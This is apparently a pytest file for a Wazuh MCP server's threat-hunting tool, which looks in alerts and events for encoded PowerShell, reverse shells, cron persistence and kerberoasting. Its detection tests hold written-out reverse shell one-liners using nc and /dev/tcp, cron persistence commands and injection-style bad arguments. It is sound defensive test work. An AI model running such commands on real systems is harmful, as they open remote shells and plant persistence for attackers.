"""
run_threat_hunt: named searches for the traces of attack techniques, with fixed patterns, over
alerts (Wazuh 4.8 to 4.14), findings (5.x) or stored events (5.x).
"""

import json
import os
from datetime import datetime, timezone

os.environ.setdefault("AUTH_MODE", "none")

import pytest  # noqa: E402

from wazuh_mcp_server import server as mcp_server  # noqa: E402
from wazuh_mcp_server import threat_hunts as th  # noqa: E402
from wazuh_mcp_server.api import wcs  # noqa: E402
from wazuh_mcp_server.api.wazuh_indexer import ALERTS_INDEX, WazuhIndexerClient  # noqa: E402
from wazuh_mcp_server.auth import AuthToken  # noqa: E402
from wazuh_mcp_server.clusters import ClusterRegistry  # noqa: E402
from wazuh_mcp_server.toolsets import TOOLSETS  # noqa: E402

WIN_V4 = {
    "timestamp": "2026-12-28T10:00:00.000+0000",
    "agent": {"id": "002", "name": "WIN-A"},
    "rule": {"id": "92057", "level": 12, "description": "Powershell.exe spawned a powershell process"},
    "data": {
        "win": {
            "system": {"eventID": "1"},
            "eventdata": {
                "commandLine": "powershell.exe -enc " + "A" * 600,
                "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "user": "CORP\\alice",
            },
        }
    },
}
AUDIT_V4 = {
    "timestamp": "2026-12-28T11:00:00.000+0000",
    "agent": {"id": "003", "name": "web-1"},
    "rule": {"id": "80792", "level": 3, "description": "Audit: Command: /usr/bin/nc"},
    "data": {"audit": {"command": "nc", "exe": "/usr/bin/nc", "auid": "1000", "execve": {"a1": "-e", "a0": "nc"}}},
    "full_log": 'type=EXECVE a0="nc" a1="-e"',
}
EVENT_V5 = {
    "@timestamp": "2026-12-28T10:00:00.000Z",
    "wazuh": {"agent": {"id": "002", "name": "WIN-A"}, "rule": {"id": "r1", "title": "Encoded PowerShell"}},
    "user": {"name": "alice"},
    "process": {"name": "powershell.exe", "command_line": "powershell.exe -enc AAAA"},
    "event": {"code": "1"},
    "message": "Process Create: powershell.exe -enc AAAA",
}


def _response(sources=(), total=None, agents=(), rules=(), users=()):
    return {
        "hits": {
            "total": {"value": len(sources) if total is None else total},
            "hits": [{"_source": s} for s in sources],
        },
        "aggregations": {
            "agents": {
                "buckets": [
                    {
                        "key": i,
                        "doc_count": n,
                        "name": {"buckets": [{"key": name}]},
                        "first": {"value_as_string": "2026-12-28T09:00:00.000Z"},
                        "last": {"value_as_string": "2026-12-28T10:00:00.000Z"},
                    }
                    for i, name, n in agents
                ]
            },
            "agent_count": {"value": len(agents)},
            "users": {"buckets": [{"key": u, "doc_count": n} for u, n in users]},
            "rules": {"buckets": [{"key": r, "doc_count": n, "name": {"buckets": [{"key": d}]}} for r, d, n in rules]},
            "over_time": {
                "interval": "1h",
                "buckets": [
                    {"key_as_string": "2026-12-28T09:00:00.000Z", "doc_count": 0},
                    {"key_as_string": "2026-12-28T10:00:00.000Z", "doc_count": len(sources)},
                ],
            },
        },
    }


class _Indexer:
    _total_hits = staticmethod(WazuhIndexerClient._total_hits)
    _without_ar_requests = staticmethod(WazuhIndexerClient._without_ar_requests)

    def __init__(self, answer):
        self.answer, self.calls = answer, []

    async def _aggregate(self, index, body):
        self.calls.append((index, body))
        return self.answer


class _Client:
    def __init__(self, answer=None, v5=False):
        self._indexer_client = _Indexer(answer or _response())
        self.v5 = v5

    async def data_is_v5(self):
        return self.v5


def _fields(clause, found=None):
    """Every field a query clause reads."""
    found = set() if found is None else found
    if isinstance(clause, dict):
        for key, value in clause.items():
            if key in ("wildcard", "term", "match_phrase"):
                found.update(value)
            else:
                _fields(value, found)
    elif isinstance(clause, list):
        for item in clause:
            _fields(item, found)
    return found


class TestCatalogue:
    def test_every_hunt_is_described_and_maps_to_a_technique(self):
        listed = th.catalogue()
        assert [h["hunt"] for h in listed] == list(th.HUNTS) and len(listed) >= 12
        for hunt in listed:
            assert hunt["title"] and hunt["looks_for"] and hunt["platform"] in ("windows", "linux", "any")
            assert mcp_server._MITRE_ID[0].fullmatch(hunt["technique"]), hunt

    def test_patterns_are_lower_case_and_non_empty(self):
        for name, hunt in th.HUNTS.items():
            assert hunt.patterns, name
            for terms in hunt.patterns:
                assert terms and all(t and t == t.lower() for t in terms), (name, terms)


class TestQuery:
    def test_4x_reads_command_line_fields_and_the_log(self):
        clause = th.hunt_clause(4, th.HUNTS["encoded_powershell"])
        assert clause["bool"]["minimum_should_match"] == 1
        fields = _fields(clause)
        assert "data.win.eventdata.commandLine" in fields and "full_log" in fields and "data.command" in fields
        assert not any(f.startswith(("process.", "event.", "message")) for f in fields)
        both = clause["bool"]["should"][0]["bool"]["filter"]
        assert both == [
            {"wildcard": {"data.win.eventdata.commandLine": {"value": "*powershell*", "case_insensitive": True}}},
            {"wildcard": {"data.win.eventdata.commandLine": {"value": "* -enc*", "case_insensitive": True}}},
        ]

    def test_5x_reads_only_fields_the_template_indexes(self):
        for hunt in th.HUNTS.values():
            fields = _fields(th.hunt_clause(5, hunt))
            assert fields <= {"process.command_line", "process.parent.command_line", "message", "event.code"}, fields
            assert "event.original" not in fields  # stored, not searchable

    def test_4x_audit_commands_are_matched_across_their_arguments(self):
        clause = th.hunt_clause(4, th.HUNTS["reverse_shell"])
        across = [c for c in clause["bool"]["should"] if _fields(c) == set(th.AUDIT_ARGS)]
        words = [c["bool"]["filter"][0]["bool"]["should"][0]["wildcard"]["data.audit.command"]["value"] for c in across]
        assert "*nc*" in words and "*bash*" in words
        windows_only = th.hunt_clause(4, th.HUNTS["shadow_copy_deletion"])
        assert not [c for c in windows_only["bool"]["should"] if _fields(c) == set(th.AUDIT_ARGS)]
        assert not [c for c in th.hunt_clause(5, th.HUNTS["reverse_shell"])["bool"]["should"] if "data.audit" in str(c)]

    def test_event_ids_with_and_without_a_condition(self):
        v4 = th.hunt_clause(4, th.HUNTS["new_local_account"])["bool"]["should"]
        assert {"term": {"data.win.system.eventID": "4720"}} in v4
        v5 = th.hunt_clause(5, th.HUNTS["new_local_account"])["bool"]["should"]
        assert {"term": {"event.code": "4720"}} in v5
        roast = th.hunt_clause(4, th.HUNTS["kerberoasting"])["bool"]["should"][-1]["bool"]["filter"]
        assert roast[0] == {"term": {"data.win.system.eventID": "4769"}}
        assert "data.win.eventdata.ticketEncryptionType" in _fields(roast[1]) and "full_log" in _fields(roast[1])

    def test_wildcard_characters_in_a_pattern_are_escaped(self):
        assert th._contains("f", "a*b?c\\")["wildcard"]["f"]["value"] == "*a\\*b\\?c\\\\*"

    def test_body(self):
        body = th.build_body(4, th.HUNTS["log_clearing"], "now-7d", "now", "003", 5, with_rules=True)
        filters = body["query"]["bool"]["filter"]
        assert filters[0] == {"range": {"timestamp": {"gte": "now-7d", "lte": "now"}}}
        assert filters[2] == {"term": {"agent.id": "003"}} and body["size"] == 5
        assert set(body["aggs"]) == {"agents", "agent_count", "users", "over_time", "rules"}
        events = th.build_body(5, th.HUNTS["log_clearing"], "now-7d", "now", None, 5, with_rules=False)
        assert "rules" not in events["aggs"] and events["aggs"]["users"]["terms"]["field"] == "user.name"


class TestRun:
    @pytest.mark.asyncio
    async def test_4x_result(self):
        answer = _response(
            [WIN_V4],
            total=3,
            agents=[("002", "WIN-A", 3)],
            rules=[("92057", "Powershell.exe spawned a powershell process", 3)],
            users=[("CORP\\alice", 3)],
        )
        client = _Client(answer)
        data = (await th.run_hunt(client, "encoded_powershell", "now-24h", "now"))["data"]
        assert client._indexer_client.calls[0][0] == ALERTS_INDEX and data["searched"] == ALERTS_INDEX
        assert data["technique"] == "T1059.001" and data["total_matches"] == 3 and data["agents_with_matches"] == 1
        assert data["agents"][0] == {
            "agent_id": "002",
            "agent_name": "WIN-A",
            "matches": 3,
            "first": "2026-12-28T09:00:00.000Z",
            "last": "2026-12-28T10:00:00.000Z",
        }
        assert data["rules"][0]["rule_id"] == "92057" and data["users"] == [{"user": "CORP\\alice", "matches": 3}]
        assert data["timeline"] == {
            "interval": "1h",
            "buckets": [{"start": "2026-12-28T10:00:00.000Z", "matches": 1}],
        }
        example = data["examples"][0]
        assert example["command_line"].startswith("powershell.exe -enc ") and example["command_line"].endswith("...")
        assert len(example["command_line"]) == th.TEXT_CHARS + 3 and example["user"] == "CORP\\alice"
        assert example["process"].endswith("powershell.exe") and example["level"] == 12
        assert "candidates to review" in data["interpretation"]

    @pytest.mark.asyncio
    async def test_4x_audit_command_is_rebuilt_from_its_arguments(self):
        data = (await th.run_hunt(_Client(_response([AUDIT_V4])), "reverse_shell", "now-24h", "now"))["data"]
        example = data["examples"][0]
        assert example["command_line"] == "nc -e" and example["process"] == "/usr/bin/nc" and example["user"] == "1000"

    @pytest.mark.asyncio
    async def test_5x_findings_and_events(self):
        client = _Client(_response([EVENT_V5], agents=[("002", "WIN-A", 1)]), v5=True)
        data = (await th.run_hunt(client, "encoded_powershell", "now-24h", "now", agent_id="002"))["data"]
        index, body = client._indexer_client.calls[0]
        assert index == wcs.FINDINGS_INDEX and "must_not" in body["query"]["bool"] and "rules" in data
        assert data["examples"][0] == {
            "timestamp": "2026-12-28T10:00:00.000Z",
            "agent_id": "002",
            "agent_name": "WIN-A",
            "rule_id": "r1",
            "rule": "Encoded PowerShell",
            "user": "alice",
            "process": "powershell.exe",
            "command_line": "powershell.exe -enc AAAA",
            "event_code": "1",
            "log": "Process Create: powershell.exe -enc AAAA",
        }
        assert data["agent_filter"] == "002" and data["wazuh_major_version"] == 5
        data = (await th.run_hunt(client, "encoded_powershell", "now-24h", "now", source="events"))["data"]
        index, body = client._indexer_client.calls[1]
        assert index == wcs.EVENTS_INDEX and "must_not" not in body["query"]["bool"] and "rules" not in data

    @pytest.mark.asyncio
    async def test_events_need_5x(self):
        client = _Client()
        with pytest.raises(ValueError, match="needs Wazuh 5.x"):
            await th.run_hunt(client, "reverse_shell", "now-24h", "now", source="events")
        assert client._indexer_client.calls == []

    @pytest.mark.asyncio
    async def test_no_match_is_not_reported_as_all_clear(self):
        data = (await th.run_hunt(_Client(), "kerberoasting", "now-24h", "now"))["data"]
        assert data["total_matches"] == 0 and data["examples"] == [] and data["timeline"]["buckets"] == []
        assert "not proof" in data["interpretation"] and "process auditing" in data["interpretation"]
        data = (await th.run_hunt(_Client(v5=True), "kerberoasting", "now-24h", "now", source="events"))["data"]
        assert "stored events" in data["interpretation"] and "process auditing" not in data["interpretation"]


async def _call(monkeypatch, client, arguments):
    monkeypatch.setattr(mcp_server, "cluster_registry", ClusterRegistry({"default": client}, "default", False))
    session = mcp_server.MCPSession("t", None)
    session._auth_token = AuthToken(
        token="t", api_key_id="x", created_at=datetime.now(timezone.utc), scopes=["wazuh:read"]
    )
    result = await mcp_server.handle_tools_call({"name": "run_threat_hunt", "arguments": arguments}, session)
    return result["isError"], result["content"][0]["text"]


class TestTool:
    @pytest.mark.asyncio
    async def test_without_a_hunt_the_catalogue_is_listed(self, monkeypatch):
        client = _Client()
        client._indexer_client = None  # the list needs no Indexer
        error, text = await _call(monkeypatch, client, {})
        assert not error and text.startswith("Threat Hunt:\n")
        hunts = json.loads(text.split("\n", 1)[1])["data"]["hunts"]
        assert {h["hunt"] for h in hunts} == set(th.HUNTS)

    @pytest.mark.asyncio
    async def test_call(self, monkeypatch):
        client = _Client(_response([WIN_V4]))
        arguments = {"hunt": "encoded_powershell", "time_range": "7d", "agent_id": "002", "limit": 3}
        error, text = await _call(monkeypatch, client, arguments)
        assert not error
        data = json.loads(text.split("\n", 1)[1])["data"]
        assert data["window"] == {"start": "now-7d", "end": "now"} and data["total_matches"] == 1
        assert client._indexer_client.calls[0][1]["size"] == 3

    @pytest.mark.asyncio
    async def test_errors(self, monkeypatch):
        client = _Client()
        error, text = await _call(monkeypatch, client, {"hunt": "reverse_shell", "source": "events"})
        assert error and "needs Wazuh 5.x" in text
        client._indexer_client = None
        error, text = await _call(monkeypatch, client, {"hunt": "reverse_shell"})
        assert error and "WAZUH_INDEXER_HOST" in text

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        "arguments",
        [
            {"hunt": "powershell* OR 1=1"},
            {"hunt": "encoded_powershell", "source": "archives"},
            {"hunt": "encoded_powershell", "agent_id": "../1"},
            {"hunt": "encoded_powershell", "time_range": "1y"},
            {"hunt": "encoded_powershell", "start": "last week"},
            {"hunt": "encoded_powershell", "limit": 51},
        ],
    )
    async def test_bad_arguments_are_refused_before_any_query(self, monkeypatch, arguments):
        client = _Client()
        error, _ = await _call(monkeypatch, client, arguments)
        assert error and client._indexer_client.calls == []

    def test_registered_read_only_with_the_hunts_in_the_schema(self):
        assert "run_threat_hunt" in mcp_server.READ_SCOPE_TOOLS and "run_threat_hunt" in TOOLSETS["analysis"]
        assert "run_threat_hunt" not in mcp_server.WRITE_SCOPE_TOOLS


def _matches(hunt, command):
    """Whether any pattern group of the hunt is wholly inside the command, as the wildcard query is."""
    text = command.lower()
    return any(all(term in text for term in group) for group in th.HUNTS[hunt].patterns)


class TestPatternsLeaveRoutineWorkAlone:
    @pytest.mark.parametrize(
        "hunt,command",
        [
            ("reverse_shell", "rsync -e ssh -az /srv/data backup@10.0.0.9:/srv/data"),
            ("scheduled_task_persistence", "crontab -l"),
            ("scheduled_task_persistence", "run-parts --report /etc/cron.daily"),
        ],
    )
    def test_not_matched(self, hunt, command):
        assert not _matches(hunt, command)

    @pytest.mark.parametrize(
        "hunt,command",
        [
            ("reverse_shell", "nc 203.0.113.7 4444 -e /bin/sh"),
            ("reverse_shell", "/usr/bin/nc -lvp 4444 -e bash"),
            ("reverse_shell", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"),
            ("scheduled_task_persistence", "crontab -e"),
            ("scheduled_task_persistence", "echo '* * * * * /tmp/x' | crontab -"),
            ("scheduled_task_persistence", "echo '* * * * * root /tmp/x' > /etc/cron.d/x"),
            ("scheduled_task_persistence", "cp /tmp/job /etc/cron.hourly/job"),
        ],
    )
    def test_still_matched(self, hunt, command):
        assert _matches(hunt, command)

    def test_a_file_integrity_alert_on_the_shadow_file_is_not_account_discovery(self):
        assert "etc shadow" not in th.HUNTS["account_discovery_burst"].log_phrases
